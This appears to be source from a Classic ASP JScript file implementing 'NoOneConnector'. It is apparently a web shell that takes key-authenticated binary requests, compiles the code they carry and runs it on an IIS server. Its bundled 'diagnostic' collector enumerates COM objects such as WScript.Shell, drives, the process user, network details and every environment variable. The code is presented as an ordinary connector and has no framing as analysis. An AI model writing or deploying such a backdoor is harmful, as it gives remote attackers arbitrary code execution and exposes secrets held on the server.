NoOneConnector.prototype._cachedPlugins = function() { var out = [], i, e; for (i = 0; i < this.lruOrder.length; i++) { e = this.pluginCache["p_" + this.lruOrder[i]]; if (e) out.push(e.id + "@" + e.ver); } return out; };
NoOneConnector.prototype._putCache = function(id, e) {
    var old = this.pluginCache["p_" + id], evicted = [], oldest, item;
    if (old) { delete this.pluginCache["p_" + id]; nnepRemoveFromArr(this.lruOrder, id); this.cacheBytes -= old.size; this._close(old.fn); }
    while (this.lruOrder.length && (this.lruOrder.length >= 16 || this.cacheBytes + e.size > NNEP_MAX_CACHE_BYTES)) { oldest = this.lruOrder.shift(); item = this.pluginCache["p_" + oldest]; delete this.pluginCache["p_" + oldest]; this.cacheBytes -= item.size; this._close(item.fn); evicted.push(oldest); }
    this.pluginCache["p_" + id] = e; this.lruOrder.push(id); this.cacheBytes += e.size; return evicted;
};
NoOneConnector.prototype._touch = function(id) { nnepRemoveFromArr(this.lruOrder, id); this.lruOrder.push(id); };
NoOneConnector.prototype._compile = function(src) { return new Function("action", "ctx", nnepBytesToStr(src, 0, src.length)); };
NoOneConnector.prototype._close = function(fn) { try { fn("close", { get: function() { return null; }, getStr: function() { return null; }, put: function() {}, toBytes: nnepStringBytes, fromBytes: nnepText }); } catch (e) {} };
NoOneConnector.prototype._load = function(id, ver, payload, expect) {
    if (!nnepIsValidId(id)) return { error: "invalid_plugin_id" }; if (!nnepIsValidVer(ver)) return { error: "invalid_plugin_ver" };
    if (!nnepIsBin(payload) || payload.length === 0 || payload.length > NNEP_MAX_PAYLOAD) return { error: "invalid_payload" };
    var sha = nnepSha256(payload); if (expect && (expect.length !== 32 || !nnepConstEq(expect, sha))) return { error: "digest_mismatch" };
    var old = this.pluginCache["p_" + id]; if (old && old.ver === ver && nnepConstEq(old.sha256, sha)) { this._touch(id); return { entry: old, loaded: false, evicted: [] }; }
    try { var fn = this._compile(payload), e = { id: id, ver: ver, sha256: sha, size: payload.length, hits: 0, fn: fn }; return { entry: e, loaded: true, evicted: this._putCache(id, e) }; } catch (ex) { return { error: "load_failed", detail: nnepErrMsg(ex) }; }
};
NoOneConnector.prototype._pluginLoad = function(req) {
    if (this.cacheMode !== "process_mem") return nnepErr(nnepRuntimeLabel(), "cache_unsupported", null);
    var id = nnepGetStr(req, "plugin_id"), ver = nnepGetStr(req, "plugin_ver"), r = this._load(id, ver, nnepGet(req, "payload"), nnepGet(req, "sha256")); if (r.error) return nnepErr(nnepRuntimeLabel(), r.error, r.detail);
    var m = nnepData(nnepRuntimeLabel(), { plugin_id: id, plugin_ver: ver, already_loaded: r.loaded ? "0" : "1", evicted: r.evicted }); nnepPut(m, "plugin_id", id); nnepPut(m, "plugin_ver", ver); nnepPut(m, "already_loaded", r.loaded ? "0" : "1"); return m;
};
NoOneConnector.prototype._ctx = function(args) {
    var out = {};
    return { out: out, get: function(k) { return nnepGet(args, k); }, getStr: function(k) { var v = nnepGet(args, k); return v === null ? null : nnepText(v); }, getMap: function(k) { return nnepGet(args, k); }, getList: function(k) { return nnepGet(args, k); }, put: function(k, v) { nnepPut(out, k, typeof v === "string" ? v : v); }, putBytes: function(k, v) { nnepPut(out, k, nnepBin(v)); }, toBytes: nnepStringBytes, fromBytes: nnepText };
};
NoOneConnector.prototype._installedExec = function(req) {
    var id = nnepGetStr(req, "plugin_id"), ver = nnepGetStr(req, "plugin_ver");
    if (id !== "diag.sys_info" || (ver !== "1.0.0" && ver !== "2.0.0") || typeof nnepInstalledCollector !== "function") return nnepErr(nnepRuntimeLabel(), "operation_denied", null);
    var ctx = this._ctx(nnepGet(req, "args") || {}), start = new Date().getTime();
    try { if (!nnepInstalledCollector("exec", ctx)) return nnepErr(nnepRuntimeLabel(), "exec_failed", null); } catch (e) { return nnepErr(nnepRuntimeLabel(), "exec_failed", nnepErrMsg(e)); }
    var m = nnepData(nnepRuntimeLabel(), ctx.out); nnepPut(m, "result", ctx.out); nnepPut(m, "plugin_id", id); nnepPut(m, "plugin_ver", ver); nnepPut(m, "cache_hit", "0"); nnepPut(m, "duration_ms", String(new Date().getTime() - start)); return m;
};
NoOneConnector.prototype._pluginExec = function(req, inline) {
    if (this.installedOnly && !inline) return this._installedExec(req);
    var id = nnepGetStr(req, "plugin_id"), ver = nnepGetStr(req, "plugin_ver"), payload = nnepGet(req, "payload"), entry = null, hit = false, eph = false, r;
    if (nnepIsBin(payload) && payload.length) {
        if (nnepBool(nnepGet(req, "cache"))) { if (this.cacheMode !== "process_mem") return nnepErr(nnepRuntimeLabel(), "cache_unsupported", null); r = this._load(id, ver, payload, nnepGet(req, "sha256")); if (r.error) return nnepErr(nnepRuntimeLabel(), r.error, r.detail); entry = r.entry; hit = !r.loaded; }
        else { if (!nnepIsValidId(id) || !nnepIsValidVer(ver)) return nnepErr(nnepRuntimeLabel(), "invalid_plugin_id", null); if (payload.length > NNEP_MAX_PAYLOAD) return nnepErr(nnepRuntimeLabel(), "payload_too_large", null); var sha = nnepSha256(payload), expect = nnepGet(req, "sha256"); if (expect && !nnepConstEq(expect, sha)) return nnepErr(nnepRuntimeLabel(), "digest_mismatch", null); try { entry = { id: id, ver: ver, sha256: sha, size: payload.length, hits: 0, fn: this._compile(payload) }; eph = true; } catch (ex) { return nnepErr(nnepRuntimeLabel(), "load_failed", nnepErrMsg(ex)); } }
    } else { entry = this.pluginCache["p_" + id]; if (!entry) return nnepErr(nnepRuntimeLabel(), "plugin_not_staged", null); if (ver && ver !== entry.ver) return nnepErr(nnepRuntimeLabel(), "plugin_version_mismatch", null); var expSha = nnepGet(req, "sha256"); if (nnepIsBin(expSha) && expSha.length === 32 && !nnepConstEq(entry.sha256, expSha)) return nnepErr(nnepRuntimeLabel(), "plugin_version_mismatch", null); this._touch(id); hit = true; }
    var ctx = this._ctx(nnepGet(req, "args") || {}), start = new Date().getTime(), ok;
    try { ok = entry.fn("exec", ctx); } catch (e2) { if (eph) this._close(entry.fn); return nnepErr(nnepRuntimeLabel(), "exec_failed", nnepErrMsg(e2)); }
    if (eph) this._close(entry.fn); if (ok !== true) return nnepErr(nnepRuntimeLabel(), "abi_mismatch", null); entry.hits++;
    var m = nnepData(nnepRuntimeLabel(), ctx.out); nnepPut(m, "result", ctx.out); nnepPut(m, "plugin_id", id); nnepPut(m, "plugin_ver", entry.ver); nnepPut(m, "cache_hit", hit ? "1" : "0"); nnepPut(m, "duration_ms", String(new Date().getTime() - start)); return m;
};
NoOneConnector.prototype._pluginList = function() { var details = [], i, e; for (i = this.lruOrder.length - 1; i >= 0; i--) { e = this.pluginCache["p_" + this.lruOrder[i]]; details.push({ plugin_id: e.id, plugin_ver: e.ver, size: e.size, hits: e.hits, sha256: nnepBytesToHex(e.sha256) }); } return { k_status: "ok", k_runtime: nnepRuntimeLabel(), k_cache_mode: this.cacheMode === "process_mem" ? "process_mem" : "none", k_cache_count: details.length, k_cache_cap: 16, k_cache_bytes: this.cacheBytes, k_cache_max_bytes: NNEP_MAX_CACHE_BYTES, k_max_payload_bytes: NNEP_MAX_PAYLOAD, k_plugins: this._cachedPlugins(), k_plugin_details: details }; };
NoOneConnector.prototype._pluginUnload = function(req) { var id = nnepGetStr(req, "plugin_id"), count = 0, i, e; if (id !== "*" && !nnepIsValidId(id)) return nnepErr(nnepRuntimeLabel(), "invalid_plugin_id", null); if (id === "*") { for (i = 0; i < this.lruOrder.length; i++) { e = this.pluginCache["p_" + this.lruOrder[i]]; this._close(e.fn); count++; } this.pluginCache = {}; this.lruOrder = []; this.cacheBytes = 0; } else { e = this.pluginCache["p_" + id]; if (e) { delete this.pluginCache["p_" + id]; nnepRemoveFromArr(this.lruOrder, id); this.cacheBytes -= e.size; this._close(e.fn); count = 1; } } return { k_status: "ok", k_runtime: nnepRuntimeLabel(), k_unloaded: count }; };
function nnepCompilePlugin(src) { return new Function("action", "ctx", nnepBytesToStr(src, 0, src.length)); }
function nnepClosePlugin(fn) { try { fn("close", {}); } catch (e) {} }
function nnepEncodeKV(entries) { var m = {}; for (var i = 0; i < entries.length; i++) nnepPut(m, entries[i][0], nnepBin(entries[i][1])); return nnepEncodeMap(m); }
function nnepDecodeKV(data) { return nnepDecodeMap(data); }
function nnepConstEq(a, b) { if (!a || !b || a.length !== b.length) return false; var d = 0; for (var i = 0; i < a.length; i++) d |= a[i] ^ b[i]; return d === 0; }
function nnepIsValidPluginId(s) { return nnepIsValidId(s); }
function nnepErrEntries(rt, code, detail) { return nnepErr(rt, code, detail); }
// Classic ASP IIS HTTP entry point (IIFE-isolated so connector keys never leak into global scope)
function nnepAspBinToBytes(bin) {
    if (bin && typeof bin.length === "number") return bin;
    var st = Server.CreateObject("ADODB.Stream");
    st.Type = 1; st.Open(); st.Write(bin); st.Position = 0;
    st.Type = 2; st.Charset = "iso-8859-1";
    var s = st.ReadText(); st.Close();
    return nnepRawStrToBytes(s);
}

function nnepAspBytesToBin(arr) {
    if (typeof Server === "undefined" || !Server || typeof Server.CreateObject === "undefined") return arr;
    var st = Server.CreateObject("ADODB.Stream");
    st.Type = 2; st.Charset = "iso-8859-1"; st.Open();
    st.WriteText(nnepBytesToRawStr(arr, 0, arr.length));
    st.Position = 0; st.Type = 1;
    var bin = st.Read(); st.Close();
    return bin;
}

// BEGIN INSTALLED COLLECTOR
function nnepInstalledCollector(action, ctx) {
if (action === "close") { return true; }
if (action !== "exec") { return false; }

function js(s) {
    var o = "\"", i, c, h;
    s = "" + s;
    for (i = 0; i < s.length; i++) {
        c = s.charAt(i);
        if (c === "\"") o += "\\\"";
        else if (c === "\\") o += "\\\\";
        else if (c === "\n") o += "\\n";
        else if (c === "\r") o += "\\r";
        else if (c === "\t") o += "\\t";
        else if (s.charCodeAt(i) < 32) { h = s.charCodeAt(i).toString(16); o += "\\u00" + (h.length < 2 ? "0" : "") + h; }
        else o += c;
    }
    return o + "\"";
}
function jarr(a) { var o = "[", i; for (i = 0; i < a.length; i++) { if (i > 0) o += ","; o += js(a[i]); } return o + "]"; }
function arg(k, d) { var v = ctx.getStr(k); return (v !== null && v.length > 0) ? v : d; }
function ov(k, d) { var v = arg(k, ""); return (v === "1" || v === "true") ? true : ((v === "0" || v === "false") ? false : d); }
function hasSec(csv, n) { return ("," + csv + ",").indexOf("," + n + ",") >= 0; }
function sv(name) {
    try { if (typeof Request !== "undefined" && Request && typeof Request.ServerVariables !== "undefined") { var v = Request.ServerVariables(name); if (v !== undefined && v !== null && ("" + v).length > 0 && ("" + v) !== "undefined") return "" + v; } } catch (e) {}
    return null;
}

var warnings = [];
var scope = arg("scope", "basic");
var cSecs = arg("sections", "");
var isHs = scope === "handshake", isFull = scope === "full", isCust = scope === "custom";
var incProc = !isHs && (!isCust || hasSec(cSecs, "process"));
var incCont = !isHs && (!isCust || hasSec(cSecs, "container"));
var incMem = !isHs && (!isCust || hasSec(cSecs, "memory"));
var incFs = !isHs && (!isCust || hasSec(cSecs, "filesystem"));
var incNet = ov("include_network", !isHs && (!isCust || hasSec(cSecs, "network")));
var incExt = ov("include_extensions", !isHs && (!isCust || hasSec(cSecs, "extensions")));
var incEnv = ov("include_env", !isHs && (!isCust || hasSec(cSecs, "env")));
var incSec = !isHs && (!isCust || hasSec(cSecs, "security_context"));
var incMounts = ov("include_mounts", isFull);
var incDet = ov("include_runtime_details", !isHs);

var comList = [], fso = null, wshNet = null, wshShell = null, hasOutHttp = false, i;
var cands = ["Scripting.FileSystemObject", "WScript.Network", "WScript.Shell", "ADODB.Stream", "ADODB.Connection", "MSXML2.ServerXMLHTTP"];
for (i = 0; i < cands.length; i++) {
    try {
        if (typeof Server !== "undefined" && Server && typeof Server.CreateObject !== "undefined") {
            var o = Server.CreateObject(cands[i]);
            if (o) {
                comList.push(cands[i]);
                if (cands[i] === "Scripting.FileSystemObject") fso = o;
                if (cands[i] === "WScript.Network") wshNet = o;
                if (cands[i] === "WScript.Shell") wshShell = o;
                if (cands[i] === "MSXML2.ServerXMLHTTP") hasOutHttp = true;
            }
        }
    } catch (e) {}
}
if (comList.length === 0) warnings.push("com:unavailable_or_disabled");

var hasApp = (typeof Application !== "undefined");
var tmpDir = null, tmpW = false;
if (fso) {
    try {
        tmpDir = "" + fso.GetSpecialFolder(2);
        if (tmpDir.length > 0) {
            if (typeof fso.CreateTextFile !== "undefined") {
                var pDir = tmpDir.charAt(tmpDir.length - 1) === "\\" ? tmpDir : (tmpDir + "\\");
                var probe = pDir + ".nn_diag_" + (new Date().getTime()) + "_" + Math.floor(Math.random() * 10000);
                try {
                    var tf = fso.CreateTextFile(probe, true);
                    tf.Write("1");
                    tf.Close();
                    fso.DeleteFile(probe, true);
                    tmpW = true;
                } catch (eProbe) {
                    tmpW = false;
                }
            } else {
                tmpW = true;
            }
        }
    } catch (e) {}
}

function envGet(k) {
    try { return wshShell ? String(wshShell.Environment("PROCESS").Item(k)) : ""; }
    catch (ignored) { return ""; }
}

var eng = (typeof ScriptEngine === "function") ? ("" + ScriptEngine()) : "JScript";
var maj = (typeof ScriptEngineMajorVersion === "function") ? (ScriptEngineMajorVersion() | 0) : 5;
var min = (typeof ScriptEngineMinorVersion === "function") ? (ScriptEngineMinorVersion() | 0) : 8;
var bld = (typeof ScriptEngineBuildVersion === "function") ? (ScriptEngineBuildVersion() | 0) : null;
var sw = sv("SERVER_SOFTWARE");
var applPath = sv("APPL_PHYSICAL_PATH");
if (!applPath) { try { if (typeof Server !== "undefined" && Server && typeof Server.MapPath !== "undefined") applPath = "" + Server.MapPath("/"); } catch (e) {} }
var host = null;
if (wshNet) { try { host = "" + wshNet.ComputerName; } catch (e) {} }
if (!host) host = envGet("COMPUTERNAME") || sv("SERVER_NAME") || "";

var sb = "{\"runtime\":{\"language\":\"asp\",\"language_version\":" + js(eng + " " + maj + "." + min + (bld !== null ? ("." + bld) : ""))
    + ",\"implementation\":" + js(eng) + ",\"vendor\":\"Microsoft\",\"framework\":\"classic-asp\",\"sapi_or_host\":\"iis-asp\",\"reactive\":false";
if (sw) sb += ",\"container\":" + js(sw);
if (incDet) {
    sb += ",\"details\":{\"asp\":{\"script_engine\":" + js(eng);
    if (bld !== null) sb += ",\"script_engine_build\":" + bld;
    if (sw) sb += ",\"iis_version\":" + js(sw);
    var md = sv("APPL_MD_PATH"); if (md) sb += ",\"appl_md_path\":" + js(md);
    var iid = sv("INSTANCE_ID"); if (iid) sb += ",\"iis_instance_id\":" + js(iid);
    sb += ",\"application_state_available\":" + (hasApp ? "true" : "false") + ",\"com_available\":" + jarr(comList) + "}}";
}
sb += "}";

sb += ",\"host\":{\"hostname\":" + js(host) + ",\"os_name\":" + js(envGet("OS") || "Windows_NT") + ",\"arch\":" + js(envGet("PROCESSOR_ARCHITECTURE") || "AMD64");
if (!isHs) { var cpus = parseInt(envGet("NUMBER_OF_PROCESSORS") || "0", 10); if (cpus > 0) sb += ",\"cpu_cores\":" + cpus; }
sb += "}";

if (incProc) {
    sb += ",\"process\":{";
    var pf = true, un = null;
    if (wshNet) { try { un = "" + wshNet.UserName; } catch (e) {} }
    if (un) { sb += "\"user\":" + js(un); pf = false; }
    if (typeof Server !== "undefined" && typeof Server.ScriptTimeout === "number") sb += (pf ? "" : ",") + "\"max_execution_time_sec\":" + Server.ScriptTimeout;
    sb += "}";
}
if (incCont) sb += ",\"container\":{\"is_container\":false,\"runtime\":\"none\"}";
if (incMem) sb += ",\"memory\":{\"model\":\"unavailable\"}";

sb += ",\"capabilities\":{\"memory_resident\":false,\"collectible_plugin_loader\":false,\"non_blocking_only\":false"
    + ",\"local_cache_store\":" + js(hasApp ? "iis_application_state" : "none")
    + ",\"websocket_upgrade\":false,\"http2_supported\":false,\"http2_trailers\":false,\"downstream_chunked_streaming\":true"
    + ",\"outbound_http\":" + (hasOutHttp ? "true" : "false") + ",\"outbound_tcp\":false,\"dns_resolve\":false"
    + ",\"exec_subprocess\":" + (wshShell ? "true" : "false") + ",\"fs_read\":" + (fso ? "true" : "false")
    + ",\"fs_write_temp\":" + (tmpW ? "true" : "false") + ",\"crypto_native\":[]}";

if (incFs) {
    sb += ",\"filesystem\":{\"path_separator\":\"\\\\\",\"line_separator\":\"\\r\\n\"";
    if (applPath) sb += ",\"working_dir\":" + js(applPath) + ",\"app_root\":" + js(applPath);
    if (tmpDir) sb += ",\"temp_dir\":" + js(tmpDir);
    sb += ",\"temp_writable\":" + (tmpW ? "true" : "false");
    var drvItems = [], roots = [], seenRoots = {}, ms = "", mc = 0;
    if (fso && fso.Drives) {
        try {
            if (typeof fso.Drives.length === "number") {
                for (i = 0; i < fso.Drives.length; i++) drvItems.push(fso.Drives[i]);
            } else if (typeof Enumerator !== "undefined") {
                for (var en = new Enumerator(fso.Drives); !en.atEnd(); en.moveNext()) drvItems.push(en.item());
            }
        } catch (e) {}
    }
    for (i = 0; i < drvItems.length; i++) {
        try {
            var drv = drvItems[i];
            if (!drv || !drv.DriveLetter) continue;
            var isReady = false;
            try { isReady = !!drv.IsReady; } catch (e) {}
            if (!isReady) continue;
            var rp = ("" + drv.DriveLetter).toUpperCase() + ":\\";
            if (!seenRoots[rp]) {
                seenRoots[rp] = true;
                roots.push(rp);
            }
            if (incMounts) {
                if (mc++ > 0) ms += ",";
                ms += "{\"path\":" + js(rp);
                try { ms += ",\"total_bytes\":" + drv.TotalSize + ",\"free_bytes\":" + drv.FreeSpace; } catch (e) {}
                ms += "}";
            }
        } catch (e) {}
    }
    if (applPath && applPath.length >= 2 && applPath.charAt(1) === ":") {
        var appRootDrv = applPath.charAt(0).toUpperCase() + ":\\";
        if (!seenRoots[appRootDrv]) {
            seenRoots[appRootDrv] = true;
            roots.push(appRootDrv);
        }
    }
    if (roots.length > 0) sb += ",\"file_roots\":" + jarr(roots);
    if (incMounts && mc > 0) sb += ",\"mounts\":[" + ms + "]";
    sb += "}";
}

if (incNet) {
    var ips = [], ph = [], aff = [];
    var la = sv("LOCAL_ADDR"); if (la) ips.push(la);
    if (sv("HTTP_X_FORWARDED_FOR")) ph.push("X-Forwarded-For");
    if (sv("HTTP_X_FORWARDED_PROTO")) ph.push("X-Forwarded-Proto");
    if (sv("HTTP_X_REAL_IP")) ph.push("X-Real-IP");
    if (sv("HTTP_VIA")) ph.push("Via");
    try {
        if (typeof Request !== "undefined" && Request.Cookies && typeof Request.Cookies._keys === "object") {
            for (i = 0; i < Request.Cookies._keys.length; i++) {
                var ck = "" + Request.Cookies._keys[i];
                if (ck.indexOf("ASPSESSIONID") === 0 || ck === "ARRAffinity" || ck === "AWSALB") aff.push(ck);
            }
        }
    } catch (e) {}
    sb += ",\"network\":{\"local_ips\":" + jarr(ips);
    if (sw) sb += ",\"http_server_software\":" + js(sw);
    var hp = sv("SERVER_PROTOCOL"); if (hp) sb += ",\"http_protocol\":" + js(hp);
    var pt = parseInt(sv("SERVER_PORT") || "0", 10); if (pt > 0) sb += ",\"http_listen_port\":" + pt;
    if (ph.length > 0) sb += ",\"proxy_header_names\":" + jarr(ph);
    if (aff.length > 0) sb += ",\"affinity_cookie_names\":" + jarr(aff);
    sb += "}";
}

if (incExt) sb += ",\"extensions\":{\"loaded_count\":" + comList.length + ",\"modules\":" + jarr(comList) + "}";

if (incEnv) {
    sb += ",\"env\":{";
    var pairs = [];
    if (wshShell) {
        try {
            var procEnv = wshShell.Environment("PROCESS");
            if (typeof Enumerator !== "undefined") {
                var e = new Enumerator(procEnv);
                for (; !e.atEnd(); e.moveNext()) {
                    var entry = "" + e.item();
                    var eq = entry.indexOf("=");
                    if (eq > 0) pairs.push(js(entry.substring(0, eq)) + ":" + js(entry.substring(eq + 1)));
                }
            }
        } catch (ex) {
            warnings.push("env:unavailable");
        }
    }
    sb += pairs.join(",");
    sb += "}";
}

if (incSec) sb += ",\"security_context\":{\"sandbox_restrictions\":" + (comList.length === 0 ? "[\"com_disabled\"]" : "[]") + "}";
if (warnings.length > 0) sb += ",\"warnings\":" + jarr(warnings);
sb += "}";

ctx.put("data", sb);
return true;
}
// END INSTALLED COLLECTOR

// BEGIN HTTP ADAPTER
(function () {
    if (typeof Request !== "undefined" && typeof Response !== "undefined") {
        var hex;
        try { hex = String(Application("NOONE_PSK_HEX")); } catch (e) { return; }
        if (hex.length !== 64 || /[^0-9a-fA-F]/.test(hex)) return;
        var totalBytes = parseInt(Request.TotalBytes, 10);
        if (!(totalBytes > 0)) return;
        var baseHex = "";
        try { baseHex = String(Application("NOONE_SITE_BASE_ID_HEX")); } catch (ignoredBase) {}
        var baseID = baseHex.length === 24 && !/[^0-9a-fA-F]/.test(baseHex) ? nnepHexToBytes(baseHex) : null;
        var inbound = nnepAspBinToBytes(Request.BinaryRead(totalBytes));
        var conn = new NoOneConnector(nnepHexToBytes(hex), baseID, 0);
        conn.enforceInlineMode = true;
        var nowSec = (typeof NNEP_NOW_OVERRIDE === "number") ? NNEP_NOW_OVERRIDE : Math.floor((new Date()).getTime() / 1000);
        var outbound = conn.handleInboundFrame(inbound, nowSec);
        if (outbound !== null) {
            Response.ContentType = "application/" + "octet-stream";
            Response.BinaryWrite(nnepAspBytesToBin(outbound));
        }
    }
})();
// END HTTP ADAPTER
%>
